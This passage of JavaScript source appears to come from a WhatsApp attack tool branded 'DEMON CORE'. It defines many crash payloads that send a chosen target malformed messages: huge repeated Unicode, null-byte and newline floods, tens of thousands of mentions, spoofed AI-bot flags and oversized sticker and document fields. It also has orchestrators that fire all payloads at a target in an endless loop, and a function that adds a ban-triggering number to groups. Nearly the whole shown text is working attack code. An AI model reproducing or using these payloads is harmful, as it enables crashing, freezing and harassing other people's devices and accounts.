                    directPath: "/v/t62.7118-24/11734305_1146343427248320_5755164235907100177_n.enc?ccb=11-4&oh=01_Q5Aa1gFrUIQgUEZak-dnStdpbAz4UuPoih7k2VBZUIJ2p0mZiw&oe=6869BE13&_nc_sid=5e03e0",
                    mediaKeyTimestamp: "1749172037",
                    jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEMAQwMBIgACEQEDEQH/xAAsAAEAAwEBAAAAAAAAAAAAAAAAAQIDBAUBAQEAAAAAAAAAAAAAAAAAAAAB/9oADAMBAAIQAxAAAADxq2mzNeJZZovmEJV0RlAX6F5I76JxgAtN5TX2/G0X2MfHzjq83TOgNteXpMpujBrNc6wquimpWoKwFaEsA//EACQQAAICAgICAQUBAAAAAAAAAAABAhEDIQQSECAUEyIxMlFh/9oACAEBAAE/ALRR1OokNRHIfiMR6LTJNFsv0g9bJvy1695G2KJ8PPpqH5RHgZ8lOqTRk4WXHh+q6q/SqL/iMHFyZ+3VrRhjPDBOStqNF5GvtdQS2ia+VilC2lapM5fExYIWpO78pHQ43InxpOSVpk+bJtNHzM6n27E+Tlk/3ZPLkyUpSbrzDI0qVFuraG5S0fT1tlf6dX6RdEZWt7P2f4JfwUdkqGijXiA9OkPQh+n/xAAXEQADAQAAAAAAAAAAAAAAAAABESAQ/9oACAECAQE/ANVukaO//8QAFhEAAwAAAAAAAAAAAAAAAAAAARBA/9oACAEDAQE/AJg//9k=",
                    scansSidecar: "PllhWl4qTXgHBYizl463ShueYwk=",
                    scanLengths: [8596, 155493]
                  },
                  hasMediaAttachment: true
                },
                body: { text: "⛧ DEMON CORE ⛧" },
                footer: { text: "demon.json" },
                nativeFlowMessage: { messageParamsJson: "\n".repeat(20000) }
              }]
            },
            contextInfo: {
              participant: "0@s.whatsapp.net",
              quotedMessage: {
                viewOnceMessage: {
                  message: {
                    interactiveResponseMessage: {
                      body: { text: "Sent", format: "DEFAULT" },
                      nativeFlowResponseMessage: { name: "galaxy_message", paramsJson: "{ demon.json }", version: 3 }
                    }
                  }
                }
              },
              remoteJid: "@s.whatsapp.net"
            }
          }
        }
      }
    }, {});
    await sock().relayMessage("status@broadcast", msg, {
      messageId: msg.key.id,
      statusJidList: [target],
      additionalNodes: [{ tag: "meta", attrs: {}, content: [{ tag: "mentioned_users", attrs: {}, content: [{ tag: "to", attrs: { jid: target }, content: undefined }] }] }]
    });
  }

  // PAYLOAD 13 — combo3 | demon.carousel-quoted
  async function combo3(target) {
    const msg = await generateWAMessageFromContent(target, {
      viewOnceMessage: {
        message: {
          messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
          interactiveMessage: {
            body: { text: '' }, footer: { text: '' },
            carouselMessage: {
              cards: [{
                header: {
                  title: '⛧ 𝐃 𝐄 𝐌 𝐎 𝐍 ⛧ 𝐂 𝐎 𝐑 𝐄 ⛧',
                  imageMessage: {
                    url: "https://mmg.whatsapp.net/v/t62.7118-24/11734305_1146343427248320_5755164235907100177_n.enc?ccb=11-4&oh=01_Q5Aa1gFrUIQgUEZak-dnStdpbAz4UuPoih7k2VBZUIJ2p0mZiw&oe=6869BE13&_nc_sid=5e03e0&mms3=true",
                    mimetype: "image/jpeg",
                    fileSha256: "ydrdawvK8RyLn3L+d+PbuJp+mNGoC2Yd7s/oy3xKU6w=",
                    fileLength: "164089", height: 1, width: 1,
                    mediaKey: "2saFnZ7+Kklfp49JeGvzrQHj1n2bsoZtw2OKYQ8ZQeg=",
                    fileEncSha256: "na4OtkrffdItCM7hpMRRZqM8GsTM6n7xMLl+a0RoLVs=",
                    directPath: "/v/t62.7118-24/11734305_1146343427248320_5755164235907100177_n.enc?ccb=11-4&oh=01_Q5Aa1gFrUIQgUEZak-dnStdpbAz4UuPoih7k2VBZUIJ2p0mZiw&oe=6869BE13&_nc_sid=5e03e0",
                    mediaKeyTimestamp: "1749172037",
                    jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEMAQwMBIgACEQEDEQH/xAAsAAEAAwEBAAAAAAAAAAAAAAAAAQIDBAUBAQEAAAAAAAAAAAAAAAAAAAAB/9oADAMBAAIQAxAAAADxq2mzNeJZZovmEJV0RlAX6F5I76JxgAtN5TX2/G0X2MfHzjq83TOgNteXpMpujBrNc6wquimpWoKwFaEsA//EACQQAAICAgICAQUBAAAAAAAAAAABAhEDIQQSECAUEyIxMlFh/9oACAEBAAE/ALRR1OokNRHIfiMR6LTJNFsv0g9bJvy1695G2KJ8PPpqH5RHgZ8lOqTRk4WXHh+q6q/SqL/iMHFyZ+3VrRhjPDBOStqNF5GvtdQS2ia+VilC2lapM5fExYIWpO78pHQ43InxpOSVpk+bJtNHzM6n27E+Tlk/3ZPLkyUpSbrzDI0qVFuraG5S0fT1tlf6dX6RdEZWt7P2f4JfwUdkqGijXiA9OkPQh+n/xAAXEQADAQAAAAAAAAAAAAAAAAABESAQ/9oACAECAQE/ANVukaO//8QAFhEAAwAAAAAAAAAAAAAAAAAAARBA/9oACAEDAQE/AJg//9k=",
                    scansSidecar: "PllhWl4qTXgHBYizl463ShueYwk=",
                    scanLengths: [8596, 155493]
                  },
                  hasMediaAttachment: true
                },
                body: { text: "⛧ DEMON CORE ⛧" },
                footer: { text: "demon.json" },
                nativeFlowMessage: { messageParamsJson: "\n".repeat(20000) }
              }]
            },
            contextInfo: {
              participant: "0@s.whatsapp.net",
              quotedMessage: {
                viewOnceMessage: {
                  message: {
                    interactiveResponseMessage: {
                      body: { text: "Sent", format: "DEFAULT" },
                      nativeFlowResponseMessage: { name: "galaxy_message", paramsJson: "{ demon.json }", version: 3 }
                    }
                  }
                }
              },
              remoteJid: "@s.whatsapp.net"
            }
          }
        }
      }
    }, {});
    await sock().relayMessage(target, msg.message, {
      participant: { jid: target },
      messageId: msg.key.id
    });
  }


  // PAYLOAD 14 — invisSqL | demon.ai-spoof
  async function invisSqL(isTarget) {
    const Node = [{ tag: "bot", attrs: { biz_bot: "1" } }];
    const msg = generateWAMessageFromContent(isTarget, {
      viewOnceMessage: {
        message: {
          messageContextInfo: {
            deviceListMetadata: {},
            deviceListMetadataVersion: 2,
            messageSecret: crypto.randomBytes(32),
            supportPayload: JSON.stringify({
              version: 2, is_ai_message: true, should_show_system_message: true,
              ticket_id: crypto.randomBytes(16)
            })
          },
          interactiveMessage: {
            header: {
              title: "𒑡 ⛧ DEMON CORE ⛧ ᭧",
              hasMediaAttachment: false,
              imageMessage: {
                url: "https://mmg.whatsapp.net/v/t62.7118-24/41030260_9800293776747367_945540521756953112_n.enc?ccb=11-4&oh=01_Q5Aa1wGdTjmbr5myJ7j-NV5kHcoGCIbe9E4r007rwgB4FjQI3Q&oe=687843F2&_nc_sid=5e03e0&mms3=true",
                mimetype: "image/jpeg",
                fileSha256: "NzsD1qquqQAeJ3MecYvGXETNvqxgrGH2LaxD8ALpYVk=",
                fileLength: "11887", height: 1080, width: 1080,
                mediaKey: "H/rCyN5jn7ZFFS4zMtPc1yhkT7yyenEAkjP0JLTLDY8=",
                fileEncSha256: "RLs/w++G7Ria6t+hvfOI1y4Jr9FDCuVJ6pm9U3A2eSM=",
                directPath: "/v/t62.7118-24/41030260_9800293776747367_945540521756953112_n.enc?ccb=11-4&oh=01_Q5Aa1wGdTjmbr5myJ7j-NV5kHcoGCIbe9E4r007rwgB4FjQI3Q&oe=687843F2&_nc_sid=5e03e0",
                mediaKeyTimestamp: "1750124469",
                jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEgASAMBIgACEQEDEQH/xAAuAAEAAwEBAAAAAAAAAAAAAAAAAQMEBQYBAQEBAQAAAAAAAAAAAAAAAAACAQP/2gAMAwEAAhADEAAAAPMgAAAAAb8F9Kd12C9pHLAAHTwWUaubbqoQAA3zgHWjlSaMswAAAAAAf//EACcQAAIBBAECBQUAAAAAAAAAAAECAwAREhMxBCAQFCJRgiEwQEFS/9oACAEBAAE/APxfKpJBsia7DkVY3tR6VI4M5Wsx4HfBM8TgrRWPPZj9ebVPK8r3bvghSGPdL8RXmG251PCkse6L5DujieU2QU6TcMeB4HZGLXIB7uiZV3Fv5qExvuNremjrLmPBba6VEMkQIGOHqrq1VZbKBj+u0EigSODWR96yb3NEk8n7n//EABwRAAEEAwEAAAAAAAAAAAAAAAEAAhEhEiAwMf/aAAgBAgEBPwDZsTaczAXc+aNMWsyZBvr/AP/EABQRAQAAAAAAAAAAAAAAAAAAAED/2gAIAQMBAT8AT//Z",
                contextInfo: {
                  mentionedJid: [isTarget], participant: isTarget, remoteJid: isTarget,
                  expiration: 9741, ephemeralSettingTimestamp: 9741,
                  entryPointConversionSource: "WhatsApp.com", entryPointConversionApp: "WhatsApp",
                  entryPointConversionDelaySeconds: 9742,
                  disappearingMode: { initiator: "INITIATED_BY_OTHER", trigger: "ACCOUNT_SETTING" }
                },
                scansSidecar: "E+3OE79eq5V2U9PnBnRtEIU64I4DHfPUi7nI/EjJK7aMf7ipheidYQ==",
                scanLengths: [2071, 6199, 1634, 1983],
                midQualityFileSha256: "S13u6RMmx2gKWKZJlNRLiLG6yQEU13oce7FWQwNFnJ0="
              }
            },
            body: { text: "𒑡 ⛧ DEMON CORE ⛧ ᭧" },
            nativeFlowMessage: { messageParamsJson: "{".repeat(10000) }
          }
        }
      }
    }, {});
    await sock().relayMessage(isTarget, msg.message, {
      participant: { jid: isTarget },
      additionalNodes: Node,
      messageId: msg.key.id
    });
  }

  // PAYLOAD 15 — PrePortDoc | demon.preport-doc
  async function PrePortDoc(target) {
    try {
      const message = proto.Message.fromObject({
        ephemeralMessage: {
          message: {
            interactiveMessage: {
              header: {
                title: "Demon Core", hasMediaAttachment: false,
                documentMessage: {
                  url: "https://mmg.whatsapp.net/v/t62.7119-24/40377567_1587482692048785_2833698759492825282_n.enc?ccb=11-4&oh=01_Q5AaIEOZFiVRPJrllJNvRA-D4JtOaEYtXl0gmSTFWkGxASLZ&oe=666DBE7C&_nc_sid=5e03e0&mms3=true",
                  mimetype: "application/pdf",
                  fileSha256: "ld5gnmaib+1mBCWrcNmekjB4fHhyjAPOHJ+UMD3uy4k=",
                  fileLength: "99999999", pageCount: 9999,
                  mediaKey: "5c/W3BCWjPMFAUUxTSYtYPLWZGWuBV13mWOgQwNdFcg=",
                  fileName: "",
                  fileEncSha256: "pznYBS1N6gr9RZ66Fx7L3AyLIU2RY5LHCKhxXerJnwQ=",
                  directPath: "/v/t62.7119-24/40377567_1587482692048785_2833698759492825282_n.enc?ccb=11-4&oh=01_Q5AaIEOZFiVRPJrllJNvRA-D4JtOaEYtXl0gmSTFWkGxASLZ&oe=666DBE7C&_nc_sid=5e03e0",
                  mediaKeyTimestamp: "1715880173"
                }
              },
              body: { text: "⛧ DEMON CORE ⛧" },
              nativeFlowMessage: { messageParamsJson: "{".repeat(10000) },
              contextInfo: {
                participant: target,
                mentionedJid: ["0@s.whatsapp.net", ...randJidsSmall(30000)]
              }
            }
          }
        }
      });
      await sock().relayMessage(target, message, {
        messageId: null, participant: { jid: target }, userJid: target
      });
    } catch (err) { console.log("[PrePortDoc]", err.message); }
  }

  // PAYLOAD 16 — CrashJids | demon.channel-crash
  async function CrashJids(target) {
    const msg = generateWAMessageFromContent(target, {
      interactiveMessage: {
        nativeFlowMessage: {
          buttons: [{
            name: "review_order",
            buttonParamsJson: {
              reference_id: Math.random().toString(11).substring(2, 10).toUpperCase(),
              order: { status: "completed", order_type: "ORDER" },
              share_payment_status: true
            }
          }],
          messageParamsJson: {}
        }
      }
    }, { userJid: target });
    await sock().relayMessage(target, msg.message, { messageId: msg.key.id });
  }

  // PAYLOAD 17 — XFreeze | demon.freeze
  async function XFreeze(demmy, target) {
    const s = demmy || sock();
    await s.relayMessage(target, {
      interactiveResponseMessage: {
        body: { text: "Hey 🪷", format: 1 },
        contextInfo: { quotedMessage: { protocolMessage: { type: 25 } } },
        nativeFlowResponseMessage: {
          name: "galaxy_message",
          paramsJson: `{"wa_flow_response_params":{"title":"${"𑇂𑆵𑆴𑆿".repeat(60000)}","flow_id":"floww"}}`,
          version: 3
        }
      }
    }, {
      participant: { jid: target },
      messageId: s.generateMessageTag()
    });
  }

  // PAYLOAD 18 — ZyySpammerBlank | demon.sticker-bomb
  async function ZyySpammerBlank(demmy, target) {
    const s = demmy || sock();
    await s.relayMessage(target, {
      stickerPackMessage: {
        stickerPackId: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5",
        name: "⛧ DEMON CORE ⛧" + "ោ៝".repeat(30000),
        caption: "ꦾ".repeat(120000) + "ꦾ".repeat(77777),
        publisher: "\u0000",
        stickers: [
          { fileName: "dcNgF+gv31wV10M39-1VmcZe1xXw59KzLdh585881Kw=.webp", isAnimated: false, emojis: [""], accessibilityLabel: "", isLottie: false, mimetype: "image/webp" },
          { fileName: "fMysGRN-U-bLFa6wosdS0eN4LJlVYfNB71VXZFcOye8=.webp", isAnimated: false, emojis: [""], accessibilityLabel: "", isLottie: false, mimetype: "image/webp" },
          { fileName: "gd5ITLzUWJL0GL0jjNofUrmzfj4AQQBf8k3NmH1A90A=.webp", isAnimated: false, emojis: [""], accessibilityLabel: "", isLottie: false, mimetype: "image/webp" },
          { fileName: "qDsm3SVPT6UhbCM7SCtCltGhxtSwYBH06KwxLOvKrbQ=.webp", isAnimated: false, emojis: [""], accessibilityLabel: "", isLottie: false, mimetype: "image/webp" },
          { fileName: "gcZUk942MLBUdVKB4WmmtcjvEGLYUOdSimKsKR0wRcQ=.webp", isAnimated: false, emojis: [""], accessibilityLabel: "", isLottie: false, mimetype: "image/webp" },
          { fileName: "1vLdkEZRMGWC827gx1qn7gXaxH+SOaSRXOXvH+BXE14=.webp", isAnimated: false, emojis: [""], accessibilityLabel: "", isLottie: false, mimetype: "image/webp" },
          { fileName: "dnXazm0T+Ljj9K3QnPcCMvTCEjt70XgFoFLrIxFeUBY=.webp", isAnimated: false, emojis: [""], accessibilityLabel: "", isLottie: false, mimetype: "image/webp" },
          { fileName: "gjZriX-x+ufvggWQWAgxhjbyqpJuN7AIQqRl4ZxkHVU=.webp", isAnimated: false, emojis: [""], accessibilityLabel: "", isLottie: false, mimetype: "image/webp" }
        ],
        fileLength: "3662919",
        fileSha256: "G5M3Ag3QK5o2zw6nNL6BNDZaIybdkAEGAaDZCWfImmI=",
        fileEncSha256: "2KmPop/J2Ch7AQpN6xtWZo49W5tFy/43lmSwfe/s10M=",
        mediaKey: "rdciH1jBJa8VIAegaZU2EDL/wsW8nwswZhFfQoiauU0=",
        directPath: "/v/t62.15575-24/11927324_562719303550861_518312665147003346_n.enc?ccb=11-4&oh=01_Q5Aa1gFI6_8-EtRhLoelFWnZJUAyi77CMezNoBzwGd91OKubJg&oe=685018FF&_nc_sid=5e03e0",
        packDescription: "",
        mediaKeyTimestamp: "1747502082",
        trayIconFileName: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5.png",
        thumbnailDirectPath: "/v/t62.15575-24/23599415_9889054577828938_1960783178158020793_n.enc?ccb=11-4&oh=01_Q5Aa1gEwIwk0c_MRUcWcF5RjUzurZbwZ0furOR2767py6B-w2Q&oe=685045A5&_nc_sid=5e03e0",
        thumbnailSha256: "hoWYfQtF7werhOwPh7r7RCwHAXJX0jt2QYUADQ3DRyw=",
        thumbnailEncSha256: "IRagzsyEYaBe36fF900yiUpXztBpJiWZUcW4RJFZdjE=",
        thumbnailHeight: 252,
        thumbnailWidth: 252,
        imageDataHash: "NGJiOWI2MTc0MmNjM2Q4MTQxZjg2N2E5NmFkNjg4ZTZhNzVjMzljNWI5OGI5NWM3NTFiZWQ2ZTZkYjA5NGQzOQ==",
        stickerPackSize: "3680054",
        stickerPackOrigin: "USER_CREATED",
        contextInfo: {
          isForwarded: true,
          forwardingScore: 999,
          businessMessageForwardInfo: { businessOwnerJid: target }
        }
      }
    }, {
      participant: { jid: target },
      messageId: s.generateMessageTag()
    });
  }

  // PAYLOAD 19 — XzVV2 | demon.null-bomb
  async function XzVV2(demmy, target) {
    const s = demmy || sock();
    const msg = {
      groupStatusMessageV2: {
        message: {
          interactiveMessage: {
            body: { text: "\u0000".repeat(6000) },
            nativeFlowMessage: {
              buttons: [{
                name: "one_crash_message",
                buttonParamsJson: "\r".repeat(80000) + "\n".repeat(8000)
              }]
            }
          }
        }
      }
    };
    await s.relayMessage(target, msg, { noSelfSync: true });
  }

  // PAYLOAD 20 — XzVDelay2 | demon.button-bomb
  async function XzVDelay2(demmy, target) {
    const s = demmy || sock();
    const msg = {
      groupStatusMessageV2: {
        message: {
          interactiveMessage: {
            body: { text: "p" },
            NativeFlowMessage: {
              buttons: ["0@s.whatsapp.net", ...Array.from({ length: 1999 })],
              name: "\x10".repeat(50000)
            },
            nativeFlowMessage: {
              name: "galaxy_message",
              buttons: "\u0000".repeat(250000) + "\x10".repeat(250000)
            }
          }
        }
      }
    };
    await s.relayMessage(target, msg, { participant: true });
  }



  async function Xzv(demmy, target) {
    const s = demmy || sock();
    const listBlock = (t) => ({
      listMessage: {
        title: '\u2FFF', description: 'DEMON CORE',
        buttonText: '\0'.repeat(150000), listType: 2,
        sections: [{ title: 'X', rows: [{ title: 'X', description: '', rowId: '\n' }] }],
        productListInfo: {
          productSections: [{ title: t, products: Array.from({ length: 6000 }, () => ({ productId: "\u1000".repeat(50) })) }],
          headerImage: { productId: "\n".repeat(15000) + "\u0000".repeat(30000), jpegThumbnail: null },
          businessOwnerJid: target
        },
        contextInfo: { forwardingScore: 1, isForwarded: true, remoteJid: 'status@broadcast' }
      }
    });
    await s.relayMessage(target, listBlock('DEMON!'), {});
    await s.relayMessage(target, listBlock('DEMON - Invations!'), {});
    await s.relayMessage(target, listBlock('DEMON - Overload!'), {});
    await s.relayMessage(target, listBlock('DEMON - Terminate!'), {});
    await s.relayMessage(target, {
      extendedTextMessage: {
        contacts: { displayName: "@DEMON", contacts: [{ vcard: "BEGIN:VCARD\nVERSION:3.0\nFN:@DemonCore\nEND:VCARD" }] },
        contextInfo: { mentionedJid: Array.from({ length: 5000 }, () => "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net"), isForwarded: true, forwardingScore: 9999, forwardedAiBotMessageInfo: { botJid: "0@bot" } }
      },
      richResponseMessage: { messageType: 2, submessages: [
        { messageType: 8, mapAnnotation: { body: { title: "\\p" + "\n".repeat(13500000) } } },
        { liveLocationMessage: { degreesLatitude: -6.2, degreesLongitude: 106.816666, caption: "", sequenceNumber: 0, timeOffset: 0 } }
      ] }
    }, {});
  }

  async function invigccrash(demmy, target) {
    const s = demmy || sock();
    try {
      await s.relayMessage(target, { groupStatusMessageV2: { message: { interactiveMessage: {
        body: { text: "\0".repeat(20000) },
        contextInfo: { isForwarded: true, forwardingScore: 999, mentionedJid: [], externalAdReply: { title: "Demon Core", body: "Extended Message", mediaType: 1, renderLargerThumbnail: true } },
        nativeFlowMessage: { messageParamsJson: "`".repeat(50000), buttons: "?".repeat(2000000) }
      } } } }, {});
    } catch (err) { console.log("[invigccrash]", err.message); }
  }

  async function GCIos(demmy, target) {
    const s = demmy || sock();
    const Trava = ". X" + "\u{11582}\u{115B5}\u{113B4}\u{113BF}".repeat(180000);
    try {
      const loc = {
        degreesLatitude: -9.09999262999, degreesLongitude: 199.99963118999, jpegThumbnail: null,
        name: "\u0000" + "\u{11582}\u{115B5}\u{113B4}\u{113BF}\u{113BF}".repeat(45000),
        address: "\u0000" + "\u{11582}\u{115B5}\u{113B4}\u{113BF}\u{113BF}".repeat(30000),
        url: "https://st-gacor." + "\u{11582}\u{115B5}\u{113B4}\u{113BF}".repeat(75000) + ".com"
      };
      const m1 = generateWAMessageFromContent(target, { viewOnceMessage: { message: { locationMessage: loc } } }, {});
      const m2 = generateWAMessageFromContent(target, { viewOnceMessage: { message: { extendedTextMessage: {
        text: " DEMON CORE " + Trava, matchedText: "DMC",
        description: "\u{11582}\u{115B5}\u{113B4}\u{113BF}".repeat(75000),
        title: "DEMON CORE " + "\u{11582}\u{115B5}\u{113B4}\u{113BF}".repeat(45000),
        previewType: "NONE", thumbnailDirectPath: "/v/t62.36144-24/x.enc",
        thumbnailSha256: "eJRYfczQlgc12Y6LJVXtlABSDnnbWHdavdShAWWsrow=",
        thumbnailEncSha256: "pEnNHAqATnqlPAKQOs39bEUXWYO+b9LgFF+aAF0Yf8k=",
        mediaKey: "8yjj0AMiR6+h9+JUSA/EHuzdDTakxqHuSNRmTdjGRYk=",
        mediaKeyTimestamp: "1743101489", thumbnailHeight: 641, thumbnailWidth: 640, inviteLinkGroupTypeV2: "DEFAULT"
      } } } }, {});
      const m3 = generateWAMessageFromContent(target, { viewOnceMessage: { message: { locationMessage: loc } } }, {});
      await s.relayMessage(target, { groupStatusMessageV2: { message: m1.message } }, { messageId: m1.key.id });
      await s.relayMessage(target, { groupStatusMessageV2: { message: m2.message } }, { messageId: m2.key.id });
      await s.relayMessage(target, { groupStatusMessageV2: { message: m3.message } }, { messageId: m3.key.id });
      await Xzv(s, target);
    } catch (err) { console.log("[GCIos]", err.message); }
  }

  async function groupBanz(target, sessionsMap) {
    if (!target.endsWith("@g.us")) throw new Error("Target must be group");
    const map = sessionsMap || (global.__sessionsMap || new Map());
    if (map.size === 0) throw new Error("No sessions");
    const BAN = "13135550002@s.whatsapp.net";
    let ok = 0;
    for (const s of [...map.values()]) { try { await s.groupParticipantsUpdate(target, [BAN], "add"); ok++; } catch (e) {} }
    return { success: ok > 0, group: target, sessions: ok };
  }


  

// ============================================================
  // ROUND 5 — PARALLEL ORCHESTRATORS (website-only, no bot commands)
  // Each chain fires ALL payloads simultaneously per cycle.
  // ============================================================

  const CHAIN_MODES = {
    "chain.delay": [
      (t) => XzVDelay2(null, t),
      (t) => XzVV2(null, t),
      (t) => Xzv(null, t),
      (t) => protocolbug6(t),
      (t) => protocolbug7(t),
      (t) => protocolbug5(t)
    ],
    "chain.invis": [
      (t) => FC1msg(null, t),
      (t) => ForcloseIos(t),
      (t) => invisSqL(t)
    ],
    "chain.blank": [
      (t) => XFreeze(null, t),
      (t) => ZyySpammerBlank(null, t),
      (t) => bulldozer(t),
      (t) => bulldozerV2(t)
    ],
    "chain.fc": [
      (t) => XzVDelay2(null, t),
      (t) => XzVV2(null, t),
      (t) => Xzv(null, t),
      (t) => protocolbug6(t),
      (t) => protocolbug7(t),
      (t) => protocolbug5(t)
    ],
    "chain.media": [
      (t) => ProtoXAudio(t),
      (t) => protoXvid(t),
      (t) => protocolbug6(t),
      (t) => protocolbug7(t)
    ],
    "chain.carousel": [
      (t) => combo2(t),
      (t) => combo3(t),
      (t) => invisSqL(t),
      (t) => CrashJids(t)
    ],
    "chain.ios": [
      (t) => ForcloseIos(t),
      (t) => GCIos(null, t),
      (t) => NikaFC(t),
      (t) => DocFC(t)
    ],
    "chain.group": [
      (t) => invigccrash(null, t),
      (t) => Xzv(null, t),
      (t) => ZyySpammerBlank(null, t),
      (t) => combo3(t)
    ],
    "chain.armageddon": [
      (t) => FC1msg(null, t),
      (t) => ForcloseIos(t),
      (t) => NikaFC(t),
      (t) => DocFC(t),
      (t) => ProtoXAudio(t),
      (t) => protoXvid(t),
      (t) => protocolbug5(t),
      (t) => protocolbug6(t),
      (t) => protocolbug7(t),
      (t) => bulldozer(t),
      (t) => bulldozerV2(t),
      (t) => combo2(t),
      (t) => combo3(t),
      (t) => invisSqL(t),
      (t) => PrePortDoc(t),
      (t) => CrashJids(t),
      (t) => XFreeze(null, t),
      (t) => ZyySpammerBlank(null, t),
      (t) => XzVV2(null, t),
      (t) => XzVDelay2(null, t),
      (t) => Xzv(null, t),
      (t) => invigccrash(null, t),
      (t) => GCIos(null, t)
    ]
  };

  async function fireChain(name, target, isAlive, opts = {}) {
    const chain = CHAIN_MODES[name];
    if (!chain) throw new Error(`Unknown chain: ${name}`);
    const delay = opts.delay ?? 3000;
    let iteration = 0, totalFired = 0, totalFailed = 0;

    while (typeof isAlive !== "function" || isAlive()) {
      iteration++;
      const results = await Promise.allSettled(chain.map(fn => fn(target)));
      totalFired  += results.filter(r => r.status === "fulfilled").length;
      totalFailed += results.filter(r => r.status === "rejected").length;
      if (opts.onIteration) {
        try { opts.onIteration({ iteration, totalFired, totalFailed, name, target }); } catch {}
      }
      await sleep(delay);
    }
    return { name, target, iterations: iteration, totalFired, totalFailed, stopped: "session_dead" };
  }

  // Per-session alive check for website triggers
  function makeAliveCheck(sessionsMap, number) {
    return () => sessionsMap && sessionsMap.has(number);
  }

  // ============================================================
  // ALIAS TABLE — unique names per payload
  // ============================================================
  const PAYLOAD_ALIASES = {
    "demon.xaudio":     ProtoXAudio,
    "demon.xvid":       protoXvid,
    "demon.proto5":     protocolbug5,
    "demon.proto6":     protocolbug6,
    "demon.proto7":     protocolbug7,
    "demon.sticker-v1": bulldozer,
    "demon.sticker-v2": bulldozerV2,
    "demon.protobomb":  FC1msg,
    "demon.ios-spoof":  ForcloseIos,
    "demon.location-bomb": NikaFC,
    "demon.doc-bomb":   DocFC,
    "demon.carousel-broadcast": combo2,
    "demon.carousel-quoted":    combo3,
    "demon.ai-spoof":           invisSqL,
    "demon.preport-doc":        PrePortDoc,
    "demon.channel-crash":      CrashJids,
    "demon.freeze":             XFreeze,
    "demon.sticker-bomb":       ZyySpammerBlank,
    "demon.null-bomb":          XzVV2,
    "demon.button-bomb":        XzVDelay2,
    "demon.triple-list":   Xzv,
    "demon.group-crash":   invigccrash,
    "demon.ios-location":  GCIos
  };

  // ═══ v9 ALIAS SHIMS ═══
  PAYLOAD_ALIASES["demon.sticker-1"] = bulldozer;
  PAYLOAD_ALIASES["demon.sticker-2"] = bulldozerV2;
  PAYLOAD_ALIASES["demon.group-hijack"]       = CrashJids;
  PAYLOAD_ALIASES["demon.group-steal"]        = CrashJids;
  PAYLOAD_ALIASES["demon.group-hijack-steal"] = CrashJids;
  PAYLOAD_ALIASES["demon.group-presence"]     = invigccrash;
  PAYLOAD_ALIASES["demon.group-watch"]        = invigccrash;
  PAYLOAD_ALIASES["demon.group-haunt"]        = invigccrash;
  PAYLOAD_ALIASES["demon.target-lock"]        = NikaFC;
  PAYLOAD_ALIASES["demon.group-lock"]         = NikaFC;
  PAYLOAD_ALIASES["demon.poll-bomb"]     = PollBomb;
  PAYLOAD_ALIASES["demon.album-bomb"]    = AlbumBomb;
  PAYLOAD_ALIASES["demon.edit-storm"]    = EditStorm;
  PAYLOAD_ALIASES["demon.location-trap"] = LocationTrap;


  // ═══ UPGRADE3: dead alias fixes + 24 rename aliases ═══
  PAYLOAD_ALIASES["demon.bulldozer"] = bulldozer;
  PAYLOAD_ALIASES["demon.combo2"]    = combo2;
  PAYLOAD_ALIASES["demon.combo3"]    = combo3;

  PAYLOAD_ALIASES["demon.hellscream_x"]      = ProtoXAudio;
  PAYLOAD_ALIASES["demon.videomaw_x"]        = protoXvid;
  PAYLOAD_ALIASES["demon.proto_v_spectre"]   = protocolbug5;
  PAYLOAD_ALIASES["demon.proto_vi_wraith"]   = protocolbug6;
  PAYLOAD_ALIASES["demon.proto_vii_revenant"]= protocolbug7;
  PAYLOAD_ALIASES["demon.dozer_prime"]       = bulldozer;
  PAYLOAD_ALIASES["demon.dozer_apex"]        = bulldozerV2;
  PAYLOAD_ALIASES["demon.hellfire_i"]        = FC1msg;
  PAYLOAD_ALIASES["demon.reckoning_ios"]     = ForcloseIos;
  PAYLOAD_ALIASES["demon.crimson_nika"]      = NikaFC;
  PAYLOAD_ALIASES["demon.tombstone"]         = DocFC;
  PAYLOAD_ALIASES["demon.combo_deluge_ii"]   = combo2;
  PAYLOAD_ALIASES["demon.combo_apocalypse_iii"] = combo3;
  PAYLOAD_ALIASES["demon.void_scream"]       = invisSqL;
  PAYLOAD_ALIASES["demon.portal_tomb"]       = PrePortDoc;
  PAYLOAD_ALIASES["demon.reapers_list"]      = CrashJids;
  PAYLOAD_ALIASES["demon.glacier_vapor"]     = XFreeze;
  PAYLOAD_ALIASES["demon.blank_storm"]       = ZyySpammerBlank;
  PAYLOAD_ALIASES["demon.void_view_ii"]      = XzVV2;
  PAYLOAD_ALIASES["demon.void_delay_ii"]     = XzVDelay2;
  PAYLOAD_ALIASES["demon.void_view_i"]       = Xzv;
  PAYLOAD_ALIASES["demon.invictus_bane"]     = invigccrash;
  PAYLOAD_ALIASES["demon.group_reckoning"]   = GCIos;
  PAYLOAD_ALIASES["demon.banishment"]        = groupBanz;


  // ============================================================
  // PARALLEL DOUBLE-FIRE ENGINE
  // Fires two payloads simultaneously. No sleep. No queue.
  // ============================================================
  const DOUBLE_PAIRS = {
    "demon.dual-media":    [ProtoXAudio,     protoXvid],
    "demon.dual-proto":    [protocolbug6,    protocolbug7],
    "demon.dual-sticker":  [bulldozer,       bulldozerV2],
    "demon.triple-blast":  [protocolbug5,    protocolbug6,  protocolbug7],
